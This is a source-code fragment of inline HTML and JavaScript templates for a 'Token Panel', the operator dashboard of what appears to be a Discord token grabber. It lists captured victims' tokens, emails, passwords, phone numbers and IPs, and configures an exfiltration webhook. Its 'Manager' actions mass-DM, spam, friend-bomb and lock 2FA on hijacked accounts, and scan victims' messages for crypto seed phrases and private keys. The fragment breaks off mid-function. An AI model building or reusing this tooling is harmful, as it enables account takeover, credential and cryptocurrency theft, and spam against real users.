# ━━━━━━━━━━━━ HTML Templates (inline) ━━━━━━━━━━━━

_LOGIN_PAGE = '''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Token Panel — Login</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Segoe UI',system-ui,-apple-system,sans-serif;background:#0a0a14;color:#e2e8f0;
min-height:100vh;display:flex;align-items:center;justify-content:center}
.login-box{background:#12121e;border:1px solid #1e293b;border-radius:16px;padding:48px;width:380px;
box-shadow:0 25px 50px rgba(0,0,0,0.5)}
.login-box h1{font-size:24px;font-weight:700;text-align:center;margin-bottom:8px;color:#fff}
.login-box p{text-align:center;color:#64748b;font-size:14px;margin-bottom:32px}
.field{margin-bottom:20px}
.field label{display:block;font-size:12px;font-weight:600;text-transform:uppercase;
color:#94a3b8;letter-spacing:0.05em;margin-bottom:6px}
.field input{width:100%;padding:12px 16px;background:#1a1a2e;border:1px solid #2d2d44;
border-radius:8px;color:#fff;font-size:15px;outline:none;transition:border-color .2s}
.field input:focus{border-color:#6366f1}
.btn{width:100%;padding:14px;background:linear-gradient(135deg,#4f46e5,#6366f1);border:none;
border-radius:8px;color:#fff;font-size:16px;font-weight:600;cursor:pointer;transition:opacity .2s}
.btn:hover{opacity:0.9}
.error{background:rgba(239,68,68,0.15);border:1px solid rgba(239,68,68,0.3);color:#f87171;
padding:10px 14px;border-radius:8px;font-size:13px;margin-bottom:16px;text-align:center}
</style>
</head>
<body>
<div class="login-box">
<h1>Token Panel</h1>
<p>Sign in to manage your tokens</p>
{{ERROR}}
<form method="POST" action="/login">
<div class="field"><label>Username</label><input type="text" name="username" required autocomplete="username"></div>
<div class="field"><label>Password</label><input type="password" name="password" required autocomplete="current-password"></div>
<button class="btn" type="submit">Sign In</button>
</form>
</div>
</body></html>'''


_DASHBOARD_PAGE = '''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Token Panel — {{IDENTIFIER}}</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Segoe UI',system-ui,-apple-system,sans-serif;background:#0a0a14;color:#e2e8f0;min-height:100vh}
.top-bar{background:#12121e;border-bottom:1px solid #1e293b;padding:0 24px;height:56px;display:flex;
align-items:center;justify-content:space-between}
.top-bar h1{font-size:18px;font-weight:700;color:#fff}
.top-bar .user-info{display:flex;align-items:center;gap:12px;font-size:14px;color:#94a3b8}
.top-bar a{color:#6366f1;text-decoration:none;font-size:13px;font-weight:600}
.top-bar a:hover{color:#818cf8}
.tabs{display:flex;background:#12121e;border-bottom:1px solid #1e293b;padding:0 24px;gap:0}
.tab{padding:14px 24px;font-size:14px;font-weight:600;color:#64748b;cursor:pointer;
border-bottom:2px solid transparent;transition:all .2s;user-select:none}
.tab:hover{color:#94a3b8}
.tab.active{color:#6366f1;border-bottom-color:#6366f1}
.content{padding:24px;max-width:1200px;margin:0 auto}
.panel{display:none}
.panel.active{display:block}
.stats-row{display:flex;gap:16px;margin-bottom:24px;flex-wrap:wrap}
.stat-card{background:#12121e;border:1px solid #1e293b;border-radius:12px;padding:20px 24px;flex:1;min-width:180px}
.stat-card .label{font-size:12px;text-transform:uppercase;letter-spacing:0.05em;color:#64748b;margin-bottom:4px}
.stat-card .value{font-size:28px;font-weight:700}
.stat-card .value.green{color:#22c55e}
.stat-card .value.red{color:#ef4444}
.stat-card .value.blue{color:#6366f1}
.stat-card .value.yellow{color:#eab308}
.token-grid{display:grid;grid-template-columns:repeat(auto-fill,minmax(340px,1fr));gap:16px}
.token-card{background:#12121e;border:1px solid #1e293b;border-radius:12px;padding:18px;
transition:border-color .2s;position:relative}
.token-card:hover{border-color:#2d2d44}
.token-card .user-row{display:flex;align-items:center;gap:12px;margin-bottom:12px}
.token-card .avatar{width:40px;height:40px;border-radius:50%;background:#1e293b;
display:flex;align-items:center;justify-content:center;font-weight:700;font-size:16px;color:#6366f1;overflow:hidden}
.token-card .avatar img{width:100%;height:100%;object-fit:cover}
.token-card .uname{font-weight:600;font-size:15px;color:#fff}
.token-card .uid{font-size:12px;color:#64748b}
.token-card .details{display:grid;grid-template-columns:1fr 1fr;gap:6px 16px;font-size:13px}
.token-card .details .lbl{color:#64748b}.token-card .details .val{color:#c7d2fe;word-break:break-all}
.token-card .token-str{background:#0a0a14;border:1px solid #1e293b;border-radius:6px;padding:8px 10px;
font-family:'Cascadia Code',monospace;font-size:11px;color:#94a3b8;margin-top:12px;
word-break:break-all;position:relative;cursor:pointer}
.token-card .token-str:hover{color:#c7d2fe}
.badge-row{display:flex;gap:4px;margin-top:8px;flex-wrap:wrap}
.badge{display:inline-block;padding:2px 8px;border-radius:4px;font-size:11px;font-weight:600}
.badge.nitro{background:rgba(244,127,255,0.15);color:#f47fff}
.badge.billing{background:rgba(34,197,94,0.15);color:#22c55e}
.badge.mfa{background:rgba(99,102,241,0.15);color:#818cf8}
.badge.phone{background:rgba(6,182,212,0.15);color:#06b6d4}
.empty-state{text-align:center;padding:64px 24px;color:#4b5563}
.empty-state .icon{font-size:48px;margin-bottom:16px}
.empty-state p{font-size:15px}
/* Variables form */
.form-section{background:#12121e;border:1px solid #1e293b;border-radius:12px;padding:24px;margin-bottom:20px}
.form-section h3{font-size:16px;font-weight:600;margin-bottom:16px;color:#fff}
.form-group{margin-bottom:18px}
.form-group label{display:block;font-size:12px;font-weight:600;text-transform:uppercase;
color:#94a3b8;letter-spacing:0.05em;margin-bottom:6px}
.form-group input,.form-group textarea{width:100%;padding:12px 16px;background:#1a1a2e;
border:1px solid #2d2d44;border-radius:8px;color:#fff;font-size:14px;outline:none;
font-family:inherit;transition:border-color .2s;resize:vertical}
.form-group input:focus,.form-group textarea:focus{border-color:#6366f1}
.form-group textarea{min-height:80px}
.save-btn{padding:12px 32px;background:linear-gradient(135deg,#4f46e5,#6366f1);border:none;
border-radius:8px;color:#fff;font-size:14px;font-weight:600;cursor:pointer;transition:opacity .2s}
.save-btn:hover{opacity:0.9}
.save-msg{display:inline-block;margin-left:12px;color:#22c55e;font-size:13px;opacity:0;transition:opacity .3s}
.save-msg.show{opacity:1}
/* Manager */
.action-grid{display:grid;grid-template-columns:repeat(auto-fill,minmax(260px,1fr));gap:16px}
.action-card{background:#12121e;border:1px solid #1e293b;border-radius:12px;padding:24px;text-align:center}
.action-card h4{font-size:15px;font-weight:600;margin-bottom:8px;color:#fff}
.action-card p{font-size:13px;color:#64748b;margin-bottom:16px}
.action-btn{padding:10px 24px;border:none;border-radius:8px;font-size:13px;font-weight:600;
cursor:pointer;transition:opacity .2s}
.action-btn:hover{opacity:0.85}
.action-btn.green{background:#22c55e;color:#fff}
.action-btn.red{background:#ef4444;color:#fff}
.action-btn.blue{background:#6366f1;color:#fff}
.action-btn.yellow{background:#eab308;color:#000}
.action-input,.action-select{width:100%;padding:8px 12px;background:#1a1a2e;border:1px solid #2d2d44;
border-radius:6px;color:#fff;font-size:13px;outline:none;margin-bottom:8px;font-family:inherit}
.action-input:focus,.action-select:focus{border-color:#6366f1}
.action-select{cursor:pointer;-webkit-appearance:none}
.import-area{width:100%;min-height:100px;padding:10px;background:#1a1a2e;border:1px solid #2d2d44;
border-radius:6px;color:#fff;font-size:12px;font-family:'Cascadia Code',monospace;outline:none;
resize:vertical;margin-bottom:8px}
.import-area:focus{border-color:#6366f1}
.confirm-overlay{position:fixed;top:0;left:0;right:0;bottom:0;background:rgba(0,0,0,0.7);
display:none;align-items:center;justify-content:center;z-index:999}
.confirm-box{background:#12121e;border:1px solid #1e293b;border-radius:12px;padding:32px;
text-align:center;max-width:400px}
.confirm-box h3{margin-bottom:12px;color:#fff}
.confirm-box p{color:#94a3b8;font-size:14px;margin-bottom:20px}
.confirm-box .btns{display:flex;gap:12px;justify-content:center}
.action-status{margin-top:10px;padding:8px 10px;background:#0a0a14;border:1px solid #1e293b;
border-radius:6px;font-size:12px;color:#94a3b8;display:none}
.action-status .s-ok{color:#22c55e}.action-status .s-fail{color:#ef4444}
.action-status .s-skip{color:#eab308}.action-status .s-prog{color:#6366f1}
.stats-filter{display:flex;gap:8px;margin-bottom:16px}
.stats-filter .sf-btn{padding:6px 16px;border:1px solid #1e293b;border-radius:6px;background:#12121e;
color:#64748b;font-size:12px;font-weight:600;cursor:pointer;transition:all .2s}
.stats-filter .sf-btn:hover{color:#94a3b8;border-color:#2d2d44}
.stats-filter .sf-btn.active{color:#6366f1;border-color:#6366f1;background:#1a1a2e}
.notifier-overlay{position:fixed;top:0;left:0;right:0;bottom:0;background:rgba(0,0,0,0.7);
display:none;align-items:center;justify-content:center;z-index:999}
.notifier-box{background:#12121e;border:1px solid #1e293b;border-radius:12px;padding:32px;
text-align:center;max-width:420px;width:90%}
.notifier-box h3{margin-bottom:8px;color:#fff;font-size:18px}
.notifier-box>p{color:#94a3b8;font-size:14px;margin-bottom:20px}
.ntoggle{display:flex;align-items:center;padding:12px 16px;margin:6px 0;background:#1a1a2e;
border:1px solid #2d2d44;border-radius:8px;color:#e2e8f0;cursor:pointer;font-size:14px;
transition:border-color .2s}
.ntoggle:hover{border-color:#6366f1}
.ntoggle input{margin-right:10px;accent-color:#6366f1}
.findings-panel{background:#0a0a14;border:1px solid #1e293b;border-radius:8px;padding:16px;margin-top:16px;
text-align:left;max-height:300px;overflow-y:auto}
.finding-item{padding:8px 12px;margin:4px 0;background:#1a1a2e;border:1px solid #2d2d44;
border-radius:6px;font-family:'Cascadia Code',monospace;font-size:12px;color:#22c55e;
word-break:break-all}
.finding-item .ftype{color:#eab308;font-weight:600;display:block;font-size:11px;margin-bottom:2px}
.finding-item .fsrc{color:#64748b;font-size:11px;display:block;margin-top:2px}
</style>
</head>
<body>
<div class="top-bar">
<h1>Token Panel &mdash; #{{IDENTIFIER}}</h1>
<div class="user-info">
<span>{{USERNAME}}</span>
<a href="#" onclick="openNotifier();return false" style="color:#eab308">&#128276; Notifier</a>
<a href="/logout">Sign Out</a>
</div>
</div>
<div class="tabs">
<div class="tab active" data-tab="valid">Valid Tokens</div>
<div class="tab" data-tab="invalid">Invalid Tokens</div>
<div class="tab" data-tab="variables">Variables</div>
<div class="tab" data-tab="manager">Manager</div>
</div>
<div class="content">
<!-- Stats time filter -->
<div class="stats-filter">
<div class="sf-btn active" data-range="all" onclick="setStatsRange('all')">All Time</div>
<div class="sf-btn" data-range="week" onclick="setStatsRange('week')">1 Week</div>
<div class="sf-btn" data-range="day" onclick="setStatsRange('day')">24h</div>
<div class="sf-btn" data-range="hour" onclick="setStatsRange('hour')">1 Hour</div>
</div>
<!-- Stats row -->
<div class="stats-row">
<div class="stat-card"><div class="label">Valid</div><div class="value green" id="stat-valid">{{VALID_COUNT}}</div></div>
<div class="stat-card"><div class="label">Invalid</div><div class="value red" id="stat-invalid">{{INVALID_COUNT}}</div></div>
<div class="stat-card"><div class="label">Nitro</div><div class="value blue" id="stat-nitro">{{NITRO_COUNT}}</div></div>
<div class="stat-card"><div class="label">With Billing</div><div class="value yellow" id="stat-billing">{{BILLING_COUNT}}</div></div>
</div>

<!-- Valid Tokens -->
<div class="panel active" id="panel-valid">
<div style="display:flex;justify-content:flex-end;margin-bottom:12px">
<select class="action-select" id="sort-valid" onchange="renderAll()" style="width:auto;min-width:200px">
<option value="default">Sort: Default</option>
<option value="nitro">Sort: Nitro</option>
<option value="billing">Sort: Billing</option>
<option value="newly_grabbed">Sort: Newly Grabbed</option>
<option value="early_supporter">Sort: Early Supporter</option>
<option value="og_username">Sort: OG Username</option>
<option value="creation_date">Sort: Oldest Accounts</option>
</select>
</div>
<div id="valid-grid"></div>
</div>

<!-- Invalid Tokens -->
<div class="panel" id="panel-invalid">
<div style="display:flex;justify-content:flex-end;margin-bottom:12px">
<select class="action-select" id="sort-invalid" onchange="renderAll()" style="width:auto;min-width:200px">
<option value="default">Sort: Default</option>
<option value="nitro">Sort: Nitro</option>
<option value="billing">Sort: Billing</option>
<option value="newly_grabbed">Sort: Newly Grabbed</option>
<option value="early_supporter">Sort: Early Supporter</option>
<option value="og_username">Sort: OG Username</option>
<option value="creation_date">Sort: Oldest Accounts</option>
</select>
</div>
<div id="invalid-grid"></div>
</div>

<!-- Variables -->
<div class="panel" id="panel-variables">
<div class="form-section">
<h3>Configuration</h3>
<div class="form-group">
<label>Webhook URL</label>
<input type="text" id="cfg-webhook" value="{{CFG_WEBHOOK}}" placeholder="https://discord.com/api/webhooks/...">
</div>
<div class="form-group">
<label>Initial Mass DM Message</label>
<textarea id="cfg-dm-message" placeholder="Message sent to all DMs after token capture">{{CFG_DM_MESSAGE}}</textarea>
</div>
<button class="save-btn" onclick="saveConfig()">Save Changes</button>
<span class="save-msg" id="save-msg">Saved!</span>
</div>
</div>

<!-- Manager -->
<div class="panel" id="panel-manager">
<div class="action-grid">
<div class="action-card" id="card-mass_dm">
<h4>Mass DM</h4>
<p>Send a DM to all friends</p>
<textarea class="action-input" id="act-dm-msg" placeholder="Message to send" style="min-height:60px;resize:vertical"></textarea>
<button class="action-btn blue" onclick="managerAction('mass_dm',{message:gv('act-dm-msg')})">Run</button>
<div class="action-status" id="status-mass_dm"></div>
</div>
<div class="action-card" id="card-channel_spam">
<h4>Channel Spam</h4>
<p>Spam messages in a channel</p>
<input type="text" class="action-input" id="act-channel-id" placeholder="Channel ID">
<input type="text" class="action-input" id="act-spam-msg" placeholder="Message">
<button class="action-btn blue" onclick="managerAction('channel_spam',{channel_id:gv('act-channel-id'),message:gv('act-spam-msg')})">Run</button>
<div class="action-status" id="status-channel_spam"></div>
</div>
<div class="action-card" id="card-join_guild">
<h4>Join Guild</h4>
<p>Join a guild by invite code (skips already in guild)</p>
<input type="text" class="action-input" id="act-invite" placeholder="Invite code">
<button class="action-btn blue" onclick="managerAction('join_guild',{invite:gv('act-invite')})">Run</button>
<div class="action-status" id="status-join_guild"></div>
</div>
<div class="action-card" id="card-join_voice">
<h4>Join Voice</h4>
<p>Join a voice channel (only tokens in guild)</p>
<input type="text" class="action-input" id="act-vc-guild" placeholder="Guild ID">
<input type="text" class="action-input" id="act-vc-channel" placeholder="Channel ID">
<button class="action-btn blue" onclick="managerAction('join_voice',{guild_id:gv('act-vc-guild'),channel_id:gv('act-vc-channel')})">Run</button>
<div class="action-status" id="status-join_voice"></div>
</div>
<div class="action-card" id="card-friend_bomb">
<h4>Friend Bomb</h4>
<p>Send friend requests to a user</p>
<input type="text" class="action-input" id="act-friend-user" placeholder="Username">
<button class="action-btn blue" onclick="managerAction('friend_bomb',{username:gv('act-friend-user')})">Run</button>
<div class="action-status" id="status-friend_bomb"></div>
</div>
<div class="action-card" id="card-status_changer">
<h4>Status Changer</h4>
<p>Change custom status on all tokens</p>
<input type="text" class="action-input" id="act-status-text" placeholder="Status text">
<select class="action-select" id="act-status-type">
<option value="online">Online</option>
<option value="idle">Idle</option>
<option value="dnd">Do Not Disturb</option>
<option value="invisible">Invisible</option>
</select>
<button class="action-btn blue" onclick="managerAction('status_changer',{text:gv('act-status-text'),type:gv('act-status-type')})">Run</button>
<div class="action-status" id="status-status_changer"></div>
</div>
<div class="action-card" id="card-nick_changer">
<h4>Nick Changer</h4>
<p>Change nickname in a guild (only tokens in guild)</p>
<input type="text" class="action-input" id="act-nick-guild" placeholder="Guild ID">
<input type="text" class="action-input" id="act-nick-name" placeholder="Nickname">
<button class="action-btn blue" onclick="managerAction('nick_changer',{guild_id:gv('act-nick-guild'),nickname:gv('act-nick-name')})">Run</button>
<div class="action-status" id="status-nick_changer"></div>
</div>
<div class="action-card" id="card-hypesquad">
<h4>HypeSquad</h4>
<p>Change HypeSquad house</p>
<select class="action-select" id="act-hypesquad">
<option value="1">Bravery</option>
<option value="2">Brilliance</option>
<option value="3">Balance</option>
</select>
<button class="action-btn blue" onclick="managerAction('hypesquad',{house:gv('act-hypesquad')})">Run</button>
<div class="action-status" id="status-hypesquad"></div>
</div>
<div class="action-card" id="card-leave_guild">
<h4>Leave Guild</h4>
<p>Leave a guild on all tokens (only tokens in guild)</p>
<input type="text" class="action-input" id="act-leave-guild" placeholder="Guild ID">
<button class="action-btn red" onclick="managerAction('leave_guild',{guild_id:gv('act-leave-guild')})">Run</button>
<div class="action-status" id="status-leave_guild"></div>
</div>
<div class="action-card" id="card-bio_changer">
<h4>Bio Changer</h4>
<p>Change bio on all tokens</p>
<textarea class="action-input" id="act-bio" placeholder="New bio text" style="min-height:60px;resize:vertical"></textarea>
<button class="action-btn blue" onclick="managerAction('bio_changer',{bio:gv('act-bio')})">Run</button>
<div class="action-status" id="status-bio_changer"></div>
</div>
<div class="action-card" id="card-display_name">
<h4>Display Name</h4>
<p>Change display name on all tokens</p>
<input type="text" class="action-input" id="act-display-name" placeholder="Display name">
<button class="action-btn blue" onclick="managerAction('display_name',{name:gv('act-display-name')})">Run</button>
<div class="action-status" id="status-display_name"></div>
</div>
<div class="action-card" id="card-recheck">
<h4>Re-check Tokens</h4>
<p>Verify which tokens are still valid</p>
<button class="action-btn blue" onclick="managerAction('recheck')">Run Check</button>
<div class="action-status" id="status-recheck"></div>
</div>
<div class="action-card" id="card-export">
<h4>Export Tokens</h4>
<p>Download valid tokens as text file</p>
<button class="action-btn green" onclick="managerAction('export')">Export .txt</button>
<div class="action-status" id="status-export"></div>
</div>
<div class="action-card" id="card-copy">
<h4>Copy All</h4>
<p>Copy all valid tokens to clipboard</p>
<button class="action-btn green" onclick="copyAllTokens()">Copy</button>
<div class="action-status" id="status-copy"></div>
</div>
<div class="action-card" id="card-lock_2fa">
<h4>Lock All 2FA</h4>
<p>Enable 2FA on all tokens</p>
<button class="action-btn yellow" onclick="confirmAction('lock_2fa','Enable 2FA on all tokens?')">Lock</button>
<div class="action-status" id="status-lock_2fa"></div>
</div>
<div class="action-card" id="card-scan_messages">
<h4>Scan Messages</h4>
<p>Scan DMs &amp; guilds for seed phrases &amp; private keys</p>
<button class="action-btn yellow" onclick="managerAction('scan_messages')">Scan</button>
<div class="action-status" id="status-scan_messages"></div>
</div>
<div class="action-card" style="grid-column:1/-1" id="card-import">
<h4>Import Tokens</h4>
<p>Paste tokens separated by newlines</p>
<textarea class="import-area" id="import-tokens-text" placeholder="token1&#10;token2&#10;token3"></textarea>
<button class="action-btn green" onclick="importTokens()">Import</button>
<div class="action-status" id="status-import"></div>
</div>
</div>
</div>
</div>

<!-- Confirm dialog -->
<div class="confirm-overlay" id="confirm-overlay">
<div class="confirm-box">
<h3>Confirm Action</h3>
<p id="confirm-text"></p>
<div class="btns">
<button class="action-btn blue" id="confirm-yes" onclick="doConfirmedAction()">Yes, proceed</button>
<button class="action-btn red" onclick="hideConfirm()">Cancel</button>
</div>
</div>
</div>

<!-- Notifier popup -->
<div class="notifier-overlay" id="notifier-overlay">
<div class="notifier-box">
<h3>&#128276; Sound Notifier</h3>
<p>Get audio alerts for key events</p>
<label class="ntoggle"><input type="checkbox" id="snd-new-token" checked onchange="saveNotifierSettings()"> New Token</label>
<label class="ntoggle"><input type="checkbox" id="snd-nitro" checked onchange="saveNotifierSettings()"> Token With Nitro</label>
<label class="ntoggle"><input type="checkbox" id="snd-billing" checked onchange="saveNotifierSettings()"> Token With Billing</label>
<label class="ntoggle"><input type="checkbox" id="snd-seed" checked onchange="saveNotifierSettings()"> Seedphrase Found</label>
<div style="margin-top:16px;display:flex;gap:8px;justify-content:center">
<button class="action-btn blue" onclick="testNotifierSounds()">Test All</button>
<button class="action-btn red" onclick="closeNotifier()">Close</button>
</div>
<div class="findings-panel" id="findings-panel" style="display:none">
<h4 style="color:#eab308;margin-bottom:8px">&#128270; Findings</h4>
<div id="findings-list"></div>
</div>
</div>
</div>

<script>
var IDENT = '{{IDENTIFIER}}';
var TOKEN_DATA = {{TOKEN_DATA_JSON}};
var _statsRange = 'all';
var _prevTokens = new Set((TOKEN_DATA.valid||[]).map(function(t){return t.token}));
var _prevNitroTokens = new Set((TOKEN_DATA.valid||[]).filter(function(t){return t.nitro}).map(function(t){return t.token}));
var _prevBillingTokens = new Set((TOKEN_DATA.valid||[]).filter(function(t){return t.has_billing}).map(function(t){return t.token}));

// ── Tabs ──
document.querySelectorAll('.tab').forEach(function(tab){
    tab.addEventListener('click',function(){
        document.querySelectorAll('.tab').forEach(function(t){t.classList.remove('active')});
        document.querySelectorAll('.panel').forEach(function(p){p.classList.remove('active')});
        tab.classList.add('active');
        document.getElementById('panel-'+tab.dataset.tab).classList.add('active');
    });
});

// ── Helpers ──
function gv(id){return document.getElementById(id).value}
function esc(s){var d=document.createElement('div');d.textContent=String(s);return d.innerHTML}

// ── Token card rendering ──
function renderTokenCard(t, showToken){
    var uname = t.display_name || t.username || '?';
    var uid = t.user_id || '?';
    var first = uname ? uname[0].toUpperCase() : '?';
    var av = t.avatar_url
        ? '<img src="'+esc(t.avatar_url)+'" alt="">'
        : esc(first);
    var badges = '';
    if(t.nitro){
        var ntMap = {0:'',1:'Classic',2:'Nitro',3:'Basic',4:'Opal',5:'Emerald',6:'Diamond'};
        var nt = ntMap[t.nitro_type||0]||'Nitro';
        badges += '<span class="badge nitro">'+(nt||'Nitro')+'</span>';
    }
    if(t.has_billing) badges += '<span class="badge billing">Billing</span>';
    if(t.mfa) badges += '<span class="badge mfa">2FA</span>';
    if(t.phone && t.phone!=='N/A') badges += '<span class="badge phone">Phone</span>';
    var details = '';
    var fields = [['Email','email'],['Phone','phone'],['Password','password'],
        ['IP','ip'],['Guilds','guilds_count'],['Friends','friend_count']];
    for(var i=0;i<fields.length;i++){
        var lbl=fields[i][0], key=fields[i][1], val=t[key];
        if(val && val!=='N/A' && val!=='?' && val!==0)
            details += '<div class="lbl">'+esc(lbl)+'</div><div class="val">'+esc(val)+'</div>';
    }
    if(t.captured_at){
        try{
            var dt=new Date(t.captured_at);
            if(!isNaN(dt.getTime())){
                var mo=['Jan','Feb','Mar','Apr','May','Jun','Jul','Aug','Sep','Oct','Nov','Dec'];
                details+='<div class="lbl">Captured</div><div class="val">'+mo[dt.getMonth()]+' '+dt.getDate()+', '+
                    ('0'+dt.getHours()).slice(-2)+':'+('0'+dt.getMinutes()).slice(-2)+'</div>';
            }
        }catch(e){}
    }
    var tokenDisplay = showToken ? esc(t.token||'?') : '\\u2022\\u2022\\u2022\\u2022\\u2022\\u2022\\u2022\\u2022';
    return '<div class="token-card">'+
        '<div class="user-row"><div class="avatar">'+av+'</div>'+
        '<div><div class="uname">'+esc(uname)+'</div><div class="uid">'+esc(uid)+'</div></div></div>'+
        '<div class="details">'+details+'</div>'+
        '<div class="badge-row">'+badges+'</div>'+
        '<div class="token-str" title="Click to copy">'+tokenDisplay+'</div></div>';
}

function isOgUsername(name){
    if(!name) return false;
    var n = name.toLowerCase();
    return n.length >= 2 && n.length <= 4 && /^[a-z]+$/.test(n);
}
function snowflakeToDate(id){
    if(!id) return 0;
    try{ return Number(BigInt(id) >> 22n) + 1420070400000; }catch(e){ return 0; }
}
function sortTokens(tokens, sortBy){
    var arr = tokens.slice();
    switch(sortBy){
        case 'nitro': arr.sort(function(a,b){ return (b.nitro?1:0)-(a.nitro?1:0); }); break;
        case 'billing': arr.sort(function(a,b){ return (b.has_billing?1:0)-(a.has_billing?1:0); }); break;
        case 'newly_grabbed': arr.sort(function(a,b){
            var da=a.captured_at?new Date(a.captured_at).getTime():0;
            var db=b.captured_at?new Date(b.captured_at).getTime():0; return db-da; }); break;
        case 'early_supporter': arr.sort(function(a,b){ return ((b.badges||0)&512?1:0)-((a.badges||0)&512?1:0); }); break;
        case 'og_username': arr.sort(function(a,b){
            var ao=isOgUsername(a.username)?1:0, bo=isOgUsername(b.username)?1:0;
            if(ao!==bo) return bo-ao;
            if(ao&&bo) return (a.username||'').length-(b.username||'').length; return 0; }); break;
        case 'creation_date': arr.sort(function(a,b){ return snowflakeToDate(a.user_id)-snowflakeToDate(b.user_id); }); break;
    }
    return arr;
}

function renderGrid(tokens, containerId, showToken){
    var el = document.getElementById(containerId);
    if(!tokens.length){
        el.className = '';
        el.innerHTML = '<div class="empty-state"><div class="icon">'+(showToken?'\\ud83d\\udced':'\\ud83d\\uddd1\\ufe0f')+'</div><p>'+
            (showToken?'No valid tokens yet.':'No invalid tokens.')+'</p></div>';
        return;
    }
    el.className = 'token-grid';
    var html = '';
    for(var i=0;i<tokens.length;i++) html += renderTokenCard(tokens[i], showToken);
    el.innerHTML = html;
    el.querySelectorAll('.token-str').forEach(function(s){
        s.addEventListener('click',function(){
            navigator.clipboard.writeText(s.textContent.trim());
            var orig=s.style.borderColor;
            s.style.borderColor='#22c55e';
            setTimeout(function(){s.style.borderColor=orig},800);
        });
    });
}

// ── Stats with time filter ──
function filterByRange(tokens, range){
    if(range==='all') return tokens;
    var now=Date.now();
    var ms={hour:3600000,day:86400000,week:604800000};
    var cutoff=now-(ms[range]||0);
    return tokens.filter(function(t){
        if(!t.captured_at) return false;
        return new Date(t.captured_at).getTime()>=cutoff;
    });
}
function setStatsRange(range){
    _statsRange=range;
    document.querySelectorAll('.sf-btn').forEach(function(b){b.classList.remove('active')});
    document.querySelector('.sf-btn[data-range="'+range+'"]').classList.add('active');
    updateStats();
}
function updateStats(){
    var v=filterByRange(TOKEN_DATA.valid||[],_statsRange);
    var inv=filterByRange(TOKEN_DATA.invalid||[],_statsRange);
    document.getElementById('stat-valid').textContent=v.length;
    document.getElementById('stat-invalid').textContent=inv.length;
    document.getElementById('stat-nitro').textContent=v.filter(function(t){return t.nitro}).length;
    document.getElementById('stat-billing').textContent=v.filter(function(t){return t.has_billing}).length;
}

function renderAll(){
    var vs=document.getElementById('sort-valid').value;
    var is_=document.getElementById('sort-invalid').value;
    renderGrid(sortTokens(TOKEN_DATA.valid||[],vs),'valid-grid',true);
    renderGrid(sortTokens(TOKEN_DATA.invalid||[],is_),'invalid-grid',false);
    updateStats();
}
renderAll();

// ── Save config ──
function saveConfig(){
    var data={
        webhook:document.getElementById('cfg-webhook').value,
        dm_message:document.getElementById('cfg-dm-message').value
    };
    fetch('/'+IDENT+'/config',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify(data)}).then(function(r){return r.json()}).then(function(j){
        if(j.ok){
            var msg=document.getElementById('save-msg');
            msg.classList.add('show');
            setTimeout(function(){msg.classList.remove('show')},2000);
        }
    });
}

// ── Live polling ──
function fetchTokensLive(){
    fetch('/'+IDENT+'/tokens_json').then(function(r){return r.json()}).then(function(data){
        if(data.valid!==undefined){
            checkForNewTokenSounds(data);
            TOKEN_DATA.valid=data.valid;
            TOKEN_DATA.invalid=data.invalid;
            renderAll();
        }
    }).catch(function(){});
}

// ── Per-card status display ──
function showCardStatus(action, html){
    var el=document.getElementById('status-'+action);
    if(el){ el.style.display='block'; el.innerHTML=html; }
}
function clearCardStatus(action){
    var el=document.getElementById('status-'+action);
    if(el){ el.style.display='none'; el.innerHTML=''; }
}

// ── Manager actions ──
var _pendingAction='';
var _pollTimer=null;

function pollStatus(){
    fetch('/'+IDENT+'/action',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify({action:'status'})}).then(function(r){return r.json()}).then(function(j){
        if(!j.action) { _pollTimer=null; return; }
        var s='<span class="s-prog">'+esc(j.action.replace(/_/g,' '))+': '+j.done+'/'+j.total+'</span>';
        if(j.success!==undefined) s+=' &mdash; <span class="s-ok">'+j.success+' ok</span>';
        if(j.errors) s+=' <span class="s-fail">'+j.errors+' fail</span>';
        if(j.skipped) s+=' <span class="s-skip">'+j.skipped+' skipped</span>';
        if(j.running){
            showCardStatus(j.action, s);
            fetchTokensLive();
            _pollTimer=setTimeout(pollStatus,2000);
        } else {
            s=s.replace('s-prog','s-ok');
            showCardStatus(j.action, s+' \\u2714');
            _pollTimer=null;
            fetchTokensLive();
        }
    });
}

function managerAction(action,extra){
    showCardStatus(action,'<span class="s-prog">Starting...</span>');
    var body={action:action};
    if(extra){Object.keys(extra).forEach(function(k){body[k]=extra[k]})}
    fetch('/'+IDENT+'/action',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify(body)}).then(function(r){return r.json()}).then(function(j){
        if(j.download){
            showCardStatus(action,'<span class="s-ok">'+esc(j.message||'Done')+'</span>');
            var blob=new Blob([j.download],{type:'text/plain'});
            var a=document.createElement('a');
            a.href=URL.createObjectURL(blob);
            a.download='tokens_'+IDENT+'.txt';
            a.click();
        } else if(j.reload){
            showCardStatus(action,'<span class="s-ok">'+esc(j.message||'Done')+'</span>');
            fetchTokensLive();
        } else {
            showCardStatus(action,'<span class="s-prog">'+esc(j.message||'Running...')+'</span>');
            if(_pollTimer) clearTimeout(_pollTimer);
            _pollTimer=setTimeout(pollStatus,2000);
        }
    });
}

function copyAllTokens(){
    var tokens=TOKEN_DATA.valid||[];
    var text=tokens.map(function(t){return t.token}).join('\\n');
    navigator.clipboard.writeText(text);
    showCardStatus('copy','<span class="s-ok">Copied '+tokens.length+' tokens</span>');
}

function importTokens(){
    var text=document.getElementById('import-tokens-text').value.trim();
    if(!text) return;
    var tokens=text.split('\\n').map(function(t){return t.trim()}).filter(function(t){return t.length>0});
    managerAction('import',{tokens:tokens});
}

function confirmAction(action,text){
    _pendingAction=action;
    document.getElementById('confirm-text').textContent=text;
    document.getElementById('confirm-overlay').style.display='flex';
}
function hideConfirm(){document.getElementById('confirm-overlay').style.display='none';_pendingAction=''}
function doConfirmedAction(){hideConfirm();managerAction(_pendingAction)}

// ── Sound Effects (Web Audio API) ──
var _audioCtx=null;
function _aud(){if(!_audioCtx)_audioCtx=new(window.AudioContext||window.webkitAudioContext)();return _audioCtx}
function playDing(){
    var c=_aud(),t=c.currentTime;
    var o=c.createOscillator(),g=c.createGain();
    o.connect(g);g.connect(c.destination);
